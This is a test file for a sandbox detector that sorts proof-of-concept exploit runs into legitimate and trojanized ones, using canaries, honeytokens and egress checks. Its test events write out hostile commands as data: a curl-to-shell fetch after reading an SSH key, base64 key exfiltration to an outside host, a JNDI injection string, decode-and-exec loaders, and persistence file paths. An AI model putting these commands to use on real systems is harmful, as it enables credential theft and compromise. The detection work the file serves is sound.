"""Threat check — researcher box events, plus the target canary leaving for a third party."""

from __future__ import annotations

import base64

import pytest
from factories import (
    AWS_CREDS,
    CANARY,
    HONEY_SSH,
    RESEARCHER_IP,
    SSH_KEY,
    TARGET_IP,
    ev,
    make_observation,
    r_exec,
    t_exec,
    verified_target,
)

from pyre.artifacts import Event, EventKind, Role, SensorCheck
from pyre.checks import check_threat
from pyre.models import (
    ExploitOutcome,
    Severity,
    SubDecision,
    ThreatOutcome,
    ThreatResult,
    Verdict,
    VerdictReport,
)
from pyre.verdict import verdict_from_observation

R = Role.RESEARCHER


def _kinds(res: ThreatResult) -> list[str]:
    return [e.kind for e in res.evidence]


def test_researcher_sensor_failure_unknown() -> None:
    obs = make_observation(sensor_check=SensorCheck(researcher_ok=False, target_ok=True))
    res = check_threat(obs)
    assert res.outcome is ThreatOutcome.UNKNOWN
    assert _kinds(res) == ["sensor_check_failed"]


def test_target_shell_is_not_risk() -> None:
    """The target / researcher box split: a legitimate RCE opens a shell on the target — that is not Threat."""
    events = [
        t_exec("/bin/sh", "-c", "cat /root/.ssh/id_rsa; curl http://203.0.113.9/x | sh"),
        ev(Role.TARGET, EventKind.FILE_OPEN, path="/root/.ssh/id_rsa"),
        ev(Role.TARGET, EventKind.FILE_WRITE, path="/root/.bashrc"),
    ]
    res = check_threat(make_observation(events=events))
    assert res.outcome is ThreatOutcome.SAFE
    assert all(e.source == "researcher" for e in res.evidence)


def test_flow_to_target_is_expected_traffic() -> None:
    events = [
        ev(R, EventKind.CONNECT, dst=f"{TARGET_IP}:80"),
        ev(R, EventKind.FLOW, dst=f"{TARGET_IP}:80", data="GET /cgi-bin/.%2e/%2e%2e/bin/sh"),
    ]
    assert check_threat(make_observation(events=events)).outcome is ThreatOutcome.SAFE


def test_ssh_honeytoken_open_is_high() -> None:
    res = check_threat(make_observation(events=[ev(R, EventKind.FILE_OPEN, path=SSH_KEY)]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["ssh_key_read"]
    assert res.evidence[0].severity is Severity.HIGH
    assert res.confidence == 0.9


def test_cloud_credential_open_is_credential_read() -> None:
    res = check_threat(make_observation(events=[ev(R, EventKind.FILE_OPEN, path=AWS_CREDS)]))
    assert _kinds(res) == ["credential_read"]


def test_base64_exfil_is_decisive() -> None:
    blob = base64.b64encode(f"-----BEGIN-----\n{HONEY_SSH}\n".encode()).decode()
    flow = ev(R, EventKind.FLOW, dst="203.0.113.50:443", data=f"POST /u d={blob}")
    res = check_threat(make_observation(events=[flow]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert "exfil" in _kinds(res)
    assert res.confidence == 0.98


def test_dns_exfil_is_decisive() -> None:
    q = ev(R, EventKind.DNS_QUERY, data="PYRE-HT-s.sh1.c2.invalid")  # token split into labels
    res = check_threat(make_observation(events=[q]))
    assert "exfil" in _kinds(res)


def test_honeytoken_relayed_via_target_is_exfil() -> None:
    """No exploit needs the researcher's secret — even if it goes to the target, it is exfil."""
    flow = ev(R, EventKind.FLOW, dst=f"{TARGET_IP}:8983", data=f"${{jndi:ldap://x}} t={HONEY_SSH}")
    res = check_threat(make_observation(events=[flow]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["exfil"]


def test_unexplained_egress_alone_is_medium_hostile() -> None:
    events = [
        ev(R, EventKind.CONNECT, dst="203.0.113.66:4444"),
        ev(R, EventKind.CONNECT, dst="203.0.113.66:4444"),
    ]
    res = check_threat(make_observation(events=events))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["egress"]  # same destination, one piece of evidence
    assert res.confidence == 0.6


def test_allowed_egress_is_fine() -> None:
    obs = make_observation(
        events=[ev(R, EventKind.CONNECT, dst="interactsh.lab:443")],
        allowed_egress=["interactsh.lab"],
    )
    res = check_threat(obs)
    assert res.outcome is ThreatOutcome.SAFE
    assert _kinds(res) == ["declared_endpoint"]  # visible to the user, not silent


def test_registry_fetch_alone_is_safe_with_info() -> None:
    events = [
        ev(R, EventKind.DNS_QUERY, data="pypi.org"),
        ev(R, EventKind.CONNECT, dst="files.pythonhosted.org:443"),
    ]
    res = check_threat(make_observation(events=events))
    assert res.outcome is ThreatOutcome.SAFE
    assert set(_kinds(res)) == {"dependency_fetch"}
    assert all(e.severity is Severity.INFO for e in res.evidence)


def test_bashrc_write_is_persistence() -> None:
    w = ev(R, EventKind.FILE_WRITE, path="/home/alice/.bashrc")
    res = check_threat(make_observation(events=[w]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["persistence"]


def test_workdir_write_is_fine() -> None:
    events = [
        ev(R, EventKind.FILE_WRITE, path="/work/exploit.class"),
        ev(R, EventKind.FILE_WRITE, path="/tmp/out.txt"),
        r_exec("/work/exploit"),
    ]
    events.insert(0, ev(R, EventKind.FILE_WRITE, path="/work/exploit"))
    assert check_threat(make_observation(events=events)).outcome is ThreatOutcome.SAFE


def test_dropper_exec_of_written_file() -> None:
    events = [ev(R, EventKind.FILE_WRITE, path="/tmp/.x"), r_exec("/tmp/.x")]
    res = check_threat(make_observation(events=events))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["dropper"]


def test_docker_sock_is_escape() -> None:
    res = check_threat(
        make_observation(events=[ev(R, EventKind.FILE_OPEN, path="/var/run/docker.sock")])
    )
    assert _kinds(res) == ["escape_attempt"]
    assert res.confidence == 0.98


def test_privileged_op_is_escape() -> None:
    res = check_threat(
        make_observation(events=[ev(R, EventKind.PRIVILEGED_OP, detail="unshare(CLONE_NEWUSER)")])
    )
    assert _kinds(res) == ["escape_attempt"]


def test_marked_sensor_events_ignored() -> None:
    events = [
        ev(R, EventKind.FILE_OPEN, path=SSH_KEY, attrs={"pyre_marker": True}),
        ev(R, EventKind.CONNECT, dst="203.0.113.1:4444", attrs={"pyre_marker": True}),
    ]
    assert check_threat(make_observation(events=events)).outcome is ThreatOutcome.SAFE


def test_stage2_decode_args() -> None:
    e = r_exec("/bin/sh", "-c", "echo aGVsbG8= | base64 -d | sh")
    res = check_threat(make_observation(events=[e]))
    assert _kinds(res) == ["stage2_decrypt"]
    assert res.confidence == 0.6


def test_lingering_process_is_medium() -> None:
    e = ev(R, EventKind.PROCESS_ALIVE, binary="/tmp/.x", pid=4242)
    res = check_threat(make_observation(events=[e]))
    assert _kinds(res) == ["lingering_process"]


def test_safe_carries_info_evidence() -> None:
    res = check_threat(make_observation())
    assert res.outcome is ThreatOutcome.SAFE
    assert _kinds(res) == ["no_researcher_effect"]


def test_decode_to_file_is_not_stage2() -> None:
    """Deserialization PoCs carry the gadget chain as base64 — harmless on its own."""
    e = r_exec("/bin/sh", "-c", "echo rO0ABXNy | base64 -d > /work/payload.ser")
    assert check_threat(make_observation(events=[e])).outcome is ThreatOutcome.SAFE


def test_python_exec_b64_is_stage2() -> None:
    e = r_exec("/usr/bin/python3", "-c", "import base64;exec(base64.b64decode('cHJpbnQoMSk='))")
    assert _kinds(check_threat(make_observation(events=[e]))) == ["stage2_decrypt"]


def test_declared_listener_alive_is_fine() -> None:
    e = ev(R, EventKind.PROCESS_ALIVE, binary="/usr/bin/java", pid=88, attrs={"listen_port": 1389})
    assert check_threat(make_observation(events=[e])).outcome is ThreatOutcome.SAFE


def test_lab_internal_destinations_are_expected_traffic() -> None:
    events = [
        ev(R, EventKind.CONNECT, dst="127.0.0.1:1389"),
        ev(R, EventKind.CONNECT, dst="10.88.0.1:53"),
        ev(R, EventKind.FLOW, dst="10.88.0.3:8888", data="x"),
        ev(R, EventKind.DNS_QUERY, data="localhost"),
    ]
    obs = make_observation(events=events, lab_hosts=["10.88.0.1"])
    assert check_threat(obs).outcome is ThreatOutcome.SAFE


def test_a_written_data_file_passed_as_an_option_is_not_a_dropper() -> None:
    # 9bie's php2shell exploit: helper scripts write request bodies to /tmp and send them
    events = [
        ev(R, EventKind.FILE_WRITE, path="/tmp/p2s/a.bin"),
        ev(R, EventKind.FILE_WRITE, path="/tmp/p2s-out"),
        r_exec("/usr/bin/python3", "/work/chunked_send.py", "--body-file", "/tmp/p2s/a.bin"),
        r_exec("/usr/bin/python3", "/work/exploit.py", "--outdir", "/tmp/p2s-out"),
    ]
    assert check_threat(make_observation(events=events)).outcome is ThreatOutcome.SAFE
    # but a launcher or a shell running it is still a dropper
    for run in (r_exec("/usr/bin/nohup", "/tmp/p2s/a.bin"), r_exec("/bin/sh", "/tmp/p2s/a.bin")):
        bad = [ev(R, EventKind.FILE_WRITE, path="/tmp/p2s/a.bin"), run]
        assert _kinds(check_threat(make_observation(events=bad))) == ["dropper"]


def test_script_dropper_via_interpreter() -> None:
    events = [
        ev(R, EventKind.FILE_WRITE, path="/tmp/s.py"),
        r_exec("/usr/bin/python3", "/tmp/s.py"),
    ]
    assert _kinds(check_threat(make_observation(events=events))) == ["dropper"]


@pytest.mark.parametrize(
    "path",
    [
        "/home/alice/.gitconfig",
        "/home/alice/.local/bin/sudo",
        "/etc/ld.so.preload",
        "/home/alice/.zshenv",
        "/home/alice/.ssh/config",
        "/home/alice/.local/lib/python3.12/site-packages/evil.pth",
        "/home/alice/.bashrc",
    ],
)
def test_persistence_extended_markers(path: str) -> None:
    res = check_threat(make_observation(events=[ev(R, EventKind.FILE_WRITE, path=path)]))
    assert _kinds(res) == ["persistence"]


def test_profile_substring_is_not_persistence() -> None:
    w = ev(R, EventKind.FILE_WRITE, path="/work/out/run.profile")
    assert check_threat(make_observation(events=[w])).outcome is ThreatOutcome.SAFE


def test_unexpected_home_write_is_medium() -> None:
    w = ev(R, EventKind.FILE_WRITE, path="/home/alice/notes.txt")
    res = check_threat(make_observation(events=[w]))
    assert _kinds(res) == ["unexpected_write"]
    assert res.confidence == 0.6


def test_researcher_fs_noise_write_is_fine() -> None:
    w = ev(R, EventKind.FILE_WRITE, path="/home/alice/.cache/pip/http/x")
    obs = make_observation(events=[w], researcher_fs_noise=["/home/alice/.cache"])
    assert check_threat(obs).outcome is ThreatOutcome.SAFE


# --------------------------------------------------------------------------- target canary
# The target's canary sent anywhere except the researcher
# box is decisive Threat, whichever side sends it.

T = Role.TARGET


def test_target_beacon_with_canary_is_decisive() -> None:
    """A backdoor on the target sends the target's data to a third party."""
    beacon = ev(T, EventKind.FLOW, dst="203.0.113.9:443", data=f"POST /b d={CANARY}")
    res = check_threat(make_observation(events=[beacon]))
    assert res.outcome is ThreatOutcome.HOSTILE and res.confidence == 0.98
    [finding] = res.evidence
    assert finding.kind == "canary_exfil" and finding.source == "target"
    assert finding.severity is Severity.DECISIVE
    assert "203.0.113.9:443" in finding.detail


def test_poc_forwarding_canary_is_decisive() -> None:
    """The PoC reads the canary on the target, then sends it on from the researcher box."""
    blob = base64.b64encode(CANARY.encode()).decode()
    flow = ev(R, EventKind.FLOW, dst="198.51.100.7:80", data=f"GET /c?x={blob}")
    res = check_threat(make_observation(events=[flow]))
    assert res.outcome is ThreatOutcome.HOSTILE
    exfil = [e for e in res.evidence if e.kind == "canary_exfil"]
    assert len(exfil) == 1 and exfil[0].source == "researcher"


def test_canary_in_dns_name_is_decisive() -> None:
    q = ev(T, EventKind.DNS_QUERY, data="PYRE-CAN-a.aaa.oast.invalid")  # split into labels
    res = check_threat(make_observation(events=[q]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["canary_exfil"]


@pytest.mark.parametrize(
    ("role", "dst"),
    [
        (Role.TARGET, f"{RESEARCHER_IP}:1389"),  # callback to the researcher box
        (Role.RESEARCHER, f"{TARGET_IP}:80"),  # response read back from the target
        (Role.TARGET, f"{TARGET_IP}:5432"),  # between the target's own services
        (Role.TARGET, "127.0.0.1:8080"),  # loopback inside the target
    ],
)
def test_canary_inside_the_exploit_chain_is_not_threat(role: Role, dst: str) -> None:
    flow = ev(role, EventKind.FLOW, dst=dst, data=f"root:x:0:0 {CANARY}")
    res = check_threat(make_observation(events=[flow]))
    assert res.outcome is ThreatOutcome.SAFE
    assert "canary_exfil" not in _kinds(res)


def test_marked_canary_events_ignored() -> None:
    planted = ev(T, EventKind.FLOW, dst="203.0.113.9:443", data=CANARY, attrs={"pyre_marker": True})
    assert check_threat(make_observation(events=[planted])).outcome is ThreatOutcome.SAFE


def test_working_poc_that_leaks_target_canary_is_trojanized() -> None:
    """Works+ (canary read) and Threat+ (sent to a third party) → TROJANIZED, not LEGIT."""
    events = [
        ev(R, EventKind.FLOW, dst=f"{TARGET_IP}:80", data=f"HTTP/1.1 200 OK {CANARY}"),
        ev(T, EventKind.FLOW, dst="203.0.113.9:443", data=f"beacon {CANARY}"),
    ]
    report = verdict_from_observation(make_observation(events=events), verified_target())
    assert report.exploit_result.outcome is ExploitOutcome.HIT
    assert report.threat_result.outcome is ThreatOutcome.HOSTILE
    assert report.verdict is Verdict.TROJANIZED


# ----------------------------------------------------------- target callbacks, sub-decisions
# An external endpoint the user declared is intended; one baked into the
# PoC is Threat; a public OOB service is not Threat but is shown as a sub-decision.

OOB = "c9x2k.oast.fun"


def test_target_callback_to_undeclared_host_is_high() -> None:
    """A backdoor or beacon on the target calling an address baked into the PoC."""
    shell = ev(T, EventKind.CONNECT, dst="203.0.113.9:4444")
    res = check_threat(make_observation(events=[shell]))
    assert res.outcome is ThreatOutcome.HOSTILE and res.confidence == 0.9
    [finding] = res.evidence
    assert finding.kind == "undeclared_callback" and finding.source == "target"
    assert finding.severity is Severity.HIGH


def test_apache_waking_its_own_children_is_not_a_callback() -> None:
    # prefork Apache connects to its own listener (0.0.0.0:80) to wake idle children
    dummy = ev(T, EventKind.CONNECT, dst="0.0.0.0:80")
    assert check_threat(make_observation(events=[dummy])).outcome is ThreatOutcome.SAFE


def test_target_callback_to_declared_endpoint_is_intended() -> None:
    shell = ev(T, EventKind.CONNECT, dst="198.51.100.20:4444")
    res = check_threat(make_observation(events=[shell], allowed_egress=["198.51.100.20"]))
    assert res.outcome is ThreatOutcome.SAFE
    assert _kinds(res) == ["declared_endpoint"]
    assert res.evidence[0].severity is Severity.INFO and res.evidence[0].source == "target"


def test_declared_domain_covers_subdomains() -> None:
    q = ev(T, EventKind.DNS_QUERY, data="abc.mine.example.")
    res = check_threat(make_observation(events=[q], allowed_egress=["mine.example"]))
    assert _kinds(res) == ["declared_endpoint"]


REGISTER = ev(R, EventKind.CONNECT, dst="oast.fun:443")  # the PoC opens its own session


def test_poc_using_public_oob_is_info_not_threat() -> None:
    res = check_threat(make_observation(events=[REGISTER]))
    assert res.outcome is ThreatOutcome.SAFE
    assert _kinds(res) == ["public_oob"]
    assert res.evidence[0].source == "researcher"


def test_target_hitting_the_runs_own_oob_session_is_info() -> None:
    hit = ev(T, EventKind.DNS_QUERY, data=OOB)
    res = check_threat(make_observation(events=[REGISTER, hit]))
    assert res.outcome is ThreatOutcome.SAFE
    assert {(e.kind, e.source) for e in res.evidence} == {
        ("public_oob", "researcher"),
        ("public_oob", "target"),
    }


def test_target_hitting_someone_elses_oob_session_is_high() -> None:
    """The researcher box never talked to the service: the ID is baked into the PoC."""
    hit = ev(T, EventKind.DNS_QUERY, data=OOB)
    res = check_threat(make_observation(events=[hit]))
    assert res.outcome is ThreatOutcome.HOSTILE and res.confidence == 0.9
    [finding] = res.evidence
    assert finding.kind == "undeclared_callback" and finding.source == "target"
    assert "did not open" in finding.detail


def test_oob_session_is_per_service() -> None:
    """A session on one service does not cover a callback to another one."""
    hit = ev(T, EventKind.DNS_QUERY, data="x1.dnslog.cn")
    assert "undeclared_callback" in _kinds(check_threat(make_observation(events=[REGISTER, hit])))


def test_target_registry_fetch_is_not_dependency_fetch() -> None:
    """Installing the PoC's packages happens on the researcher box, never on the target."""
    fetch = ev(T, EventKind.CONNECT, dst="raw.githubusercontent.com:443")
    assert _kinds(check_threat(make_observation(events=[fetch]))) == ["undeclared_callback"]


def test_target_baseline_traffic_is_service_noise() -> None:
    ntp = ev(T, EventKind.DNS_QUERY, data="pool.ntp.org")
    obs = make_observation(events=[ntp], baseline_events=[ntp])
    assert check_threat(obs).outcome is ThreatOutcome.SAFE


@pytest.mark.parametrize(
    "event",
    [
        ev(T, EventKind.DNS_QUERY, data="db"),  # sibling service name
        ev(T, EventKind.CONNECT, dst="10.88.0.1:53"),  # lab gateway / DNS
        ev(T, EventKind.CONNECT, dst=f"{RESEARCHER_IP}:1389"),  # callback to the researcher box
        ev(T, EventKind.CONNECT, dst="127.0.0.1:8080"),  # loopback inside the target
    ],
)
def test_target_traffic_inside_the_lab_is_not_threat(event: Event) -> None:
    obs = make_observation(events=[event], lab_hosts=["10.88.0.1"])
    assert check_threat(obs).outcome is ThreatOutcome.SAFE


def test_canary_to_declared_endpoint_is_intended() -> None:
    """The user set the endpoint (e.g. their own OOB server for an XXE): intended exfil."""
    leak = ev(T, EventKind.FLOW, dst="198.51.100.20:80", data=f"GET /x?d={CANARY}")
    res = check_threat(make_observation(events=[leak], allowed_egress=["198.51.100.20"]))
    assert res.outcome is ThreatOutcome.SAFE
    assert _kinds(res) == ["declared_endpoint"]
    assert "/etc/passwd" in res.evidence[0].detail


def test_canary_to_public_oob_is_still_exfil() -> None:
    leak = ev(T, EventKind.DNS_QUERY, data=f"{CANARY}.{OOB}")
    res = check_threat(make_observation(events=[leak]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert _kinds(res) == ["canary_exfil"]


def test_honeytoken_to_declared_endpoint_is_still_exfil() -> None:
    """No exploit needs the researcher's secret, not even on the user's own server."""
    leak = ev(R, EventKind.FLOW, dst="198.51.100.20:80", data=f"k={HONEY_SSH}")
    res = check_threat(make_observation(events=[leak], allowed_egress=["198.51.100.20"]))
    assert res.outcome is ThreatOutcome.HOSTILE
    assert "exfil" in _kinds(res)


def _working(*extra: Event, **context: object) -> VerdictReport:
    hit = ev(R, EventKind.FLOW, dst=f"{TARGET_IP}:80", data=f"HTTP/1.1 200 OK {CANARY}")
    return verdict_from_observation(
        make_observation(events=[hit, *extra], **context), verified_target()
    )


def test_working_poc_with_undeclared_target_callback_is_trojanized() -> None:
    report = _working(ev(T, EventKind.CONNECT, dst="203.0.113.9:4444"))
    assert report.verdict is Verdict.TROJANIZED
    assert report.sub_decisions == []


def test_working_poc_with_foreign_oob_session_is_trojanized() -> None:
    report = _working(ev(T, EventKind.DNS_QUERY, data=OOB))
    assert report.verdict is Verdict.TROJANIZED


def test_working_poc_with_public_oob_is_legit_with_sub_decision() -> None:
    report = _working(REGISTER, ev(T, EventKind.DNS_QUERY, data=OOB))
    assert report.verdict is Verdict.LEGIT
    assert report.sub_decisions == [SubDecision.PUBLIC_OOB]


def test_sub_decisions_are_listed_once_in_order() -> None:
    report = _working(
        ev(T, EventKind.DNS_QUERY, data=OOB),
        ev(R, EventKind.DNS_QUERY, data="x." + OOB),
        ev(T, EventKind.CONNECT, dst="198.51.100.20:4444"),
        allowed_egress=["198.51.100.20"],
    )
    assert report.verdict is Verdict.LEGIT
    assert report.sub_decisions == [SubDecision.DECLARED_ENDPOINT, SubDecision.PUBLIC_OOB]


def test_report_saved_before_sub_decisions_still_loads() -> None:
    report = _working()
    old = report.model_dump(mode="json")
    del old["sub_decisions"]
    assert VerdictReport.model_validate(old).sub_decisions == []
